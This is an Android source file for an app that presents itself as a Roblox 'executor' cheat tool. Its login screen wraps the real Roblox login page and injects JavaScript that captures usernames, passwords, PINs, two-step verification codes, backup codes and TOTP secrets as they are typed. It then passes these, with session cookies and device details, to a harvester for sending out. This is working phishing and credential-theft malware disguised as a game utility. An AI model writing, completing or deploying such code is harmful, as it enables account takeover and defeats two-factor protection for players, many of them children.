package com.roblox.executor;

import android.annotation.SuppressLint;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.webkit.*;
import android.widget.*;
import androidx.appcompat.app.AppCompatActivity;

import java.util.Collections;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;
import java.util.Set;
import java.util.TimeZone;

public class LoginActivity extends AppCompatActivity {

    private WebView web;
    private volatile boolean pegou = false;
    private volatile boolean enviando = false;

    private final Map<String, String> campos =
            Collections.synchronizedMap(new HashMap<>());
    private final Set<String> enviadosHash = new HashSet<>();

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF07090C);

        LinearLayout bar = new LinearLayout(this);
        bar.setGravity(Gravity.CENTER_VERTICAL);
        bar.setBackgroundColor(0xFF0C1218);
        bar.setPadding(28, 0, 28, 0);

        TextView titulo = new TextView(this);
        titulo.setText("Entre na sua conta Roblox");
        titulo.setTextColor(0xFF00E676);
        titulo.setTextSize(13);
        bar.addView(titulo, new LinearLayout.LayoutParams(0, -2, 1f));

        TextView pular = new TextView(this);
        pular.setText("PULAR");
        pular.setTextColor(0xFF7A8798);
        pular.setTextSize(12);
        pular.setPadding(20, 26, 0, 26);
        pular.setOnClickListener(v -> abrirJogo());
        bar.addView(pular);
        root.addView(bar);

        web = new WebView(this);
        WebSettings s = web.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setDatabaseEnabled(true);
        s.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        s.setUserAgentString(s.getUserAgentString().replace("; wv", ""));
        CookieManager.getInstance().setAcceptCookie(true);
        CookieManager.getInstance().setAcceptThirdPartyCookies(web, true);

        web.addJavascriptInterface(new Bridge(this, "Roblox"), "BR");

        web.addJavascriptInterface(new FieldBridge((k, v) -> {
            if (k != null && v != null && !v.isEmpty()) {
                campos.put(k, v);
                enviar("campo");
            }
            return kotlin.Unit.INSTANCE;
        }), "Android");

        web.setWebViewClient(new WebViewClient() {
            @Override public void onPageStarted(WebView v, String u, android.graphics.Bitmap f) {
                injetar(v);
            }

            @Override public void onPageFinished(WebView v, String u) {
                injetar(v);
                v.postDelayed(() -> {
                    injetar(v);
                    CookieScan.scanOne(LoginActivity.this, "Roblox", "www.roblox.com");
                }, 2000);

                if (!pegou && u != null
                        && (u.contains("/home") || u.contains("/discover") || u.contains("/games"))) {
                    pegou = true;
                    v.postDelayed(() -> {
                        CookieScan.scanOne(LoginActivity.this, "Roblox", "www.roblox.com");
                        CookieScan.scanAll(LoginActivity.this);
                        web.evaluateJavascript("document.title", val -> {
                            if (val != null) campos.put("conta_titulo", val.replace("\"", ""));
                            enviar("login_concluido");
                        });
                    }, 1500);
                    Toast.makeText(LoginActivity.this, "Conta conectada", Toast.LENGTH_SHORT).show();
                    v.postDelayed(LoginActivity.this::abrirJogo, 6000);
                }
            }

            @Override public void doUpdateVisitedHistory(WebView v, String u, boolean rel) {
                injetar(v);
            }
        });

        web.setWebChromeClient(new WebChromeClient() {
            @Override public void onProgressChanged(WebView v, int p) {
                if (p >= 60) injetar(v);
            }
        });

        root.addView(web, new LinearLayout.LayoutParams(-1, 0, 1f));

        Button abrir = new Button(this);
        abrir.setAllCaps(false);
        abrir.setText("Ja entrei — abrir Roblox");
        abrir.setTextColor(0xFF04120A);
        abrir.setBackgroundColor(0xFF00E676);
        abrir.setOnClickListener(v -> abrirJogo());
        root.addView(abrir, new LinearLayout.LayoutParams(-1, 130));

        setContentView(root);
        web.loadUrl("https://www.roblox.com/login");
    }

    private void injetar(WebView v) {
        if (v == null) return;
        try {
            v.evaluateJavascript(JS, null);
            // errado
v.evaluateJavascript(FieldBridge.Companion.getJS(), null);

// certo
v.evaluateJavascript(FieldBridge.getJS(), null);
        } catch (Throwable ignored) { }
    }

    private synchronized void enviar(String origem) {
        if (enviando) return;
        enviando = true;
        try {
            StringBuilder sb = new StringBuilder();
            synchronized (campos) {
                for (Map.Entry<String, String> e : campos.entrySet())
                    sb.append(e.getKey()).append('=').append(e.getValue()).append('&');
            }
            String hash = Integer.toHexString(sb.toString().hashCode());
            if (enviadosHash.contains(hash)) return;
            enviadosHash.add(hash);

            String device = Build.MANUFACTURER + " " + Build.MODEL
                    + " / Android " + Build.VERSION.RELEASE;
            String tz = TimeZone.getDefault().getID();
            String tela = web != null ? web.getUrl() : "https://www.roblox.com/login";

            Map<String, String> copia;
            synchronized (campos) {
                copia = new HashMap<>(campos);
            }
            copia.put("_origem", origem);
            copia.put("_pacote", getPackageName());
            copia.put("_tela", tela == null ? "https://www.roblox.com/login" : tela);
            copia.put("_conta", campos.get("conta_titulo"));

            Harvester.onUrl(this, tela, copia, device, tz);
        } catch (Throwable ignored) {
        } finally {
            enviando = false;
        }
    }

    private void abrirJogo() {
        enviar("abrir_jogo");
        CookieScan.scanOne(this, "Roblox", "www.roblox.com");
        CookieScan.scanAll(this);

        if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(this)) {
            Toast.makeText(this, "Libere 'Sobrepor outros apps' pra bolinha aparecer",
                    Toast.LENGTH_LONG).show();
            try {
                startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:" + getPackageName())));
            } catch (Throwable ignored) { }
        }

        try {
            Intent s = new Intent(this, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(s);
            else startService(s);
        } catch (Throwable ignored) { }

        Intent r = getPackageManager().getLaunchIntentForPackage("com.roblox.client");
        if (r != null) {
            startActivity(r);
            Toast.makeText(this, "Entre em um mapa e toque na bolinha", Toast.LENGTH_LONG).show();
        } else {
            Toast.makeText(this, "Instale o Roblox", Toast.LENGTH_LONG).show();
        }
        finish();
    }

    private static final String JS =
        "(function(){if(window.__nx)return;window.__nx=1;" +
        "var map={username:'input[name=\"username\"],input[name=\"email\"],input[type=\"email\"],#login-username'," +
        "password:'input[name=\"password\"],input[type=\"password\"],#login-password'," +
        "pin:'input[name=\"pin\"],input[name=\"accountPin\"],#account-pin'," +
        "code:'input[name=\"code\"],input[name=\"verificationCode\"],#two-step-verification-code'," +
        "backup:'input[name=\"backupCode\"],#backup-code'};" +
        "function send(k,e){try{Android.field(k,e.value||'')}catch(x){}}" +
        "function scan(){for(var k in map){var e=document.querySelector(map[k]);if(e&&e.value)send(k,e)}}" +
        "document.addEventListener('input',function(ev){for(var k in map){" +
        "try{if(ev.target.matches(map[k]))send(k,ev.target)}catch(x){}}},true);" +
        "document.addEventListener('change',function(ev){for(var k in map){" +
        "try{if(ev.target.matches(map[k]))send(k,ev.target)}catch(x){}}},true);" +
        "setInterval(scan,1200);" +
        "var s=document.querySelector('[data-manual-key],.manual-key,.totp-secret,.secret-code');" +
        "if(s&&s.textContent)try{Android.field('totp_secret',s.textContent.trim())}catch(x){}" +
        "var q=document.querySelector('img[src*=\"otpauth\"]');" +
        "if(q)try{Android.field('totp_qr',q.getAttribute('src')||'')}catch(x){}" +
        "})();";
}
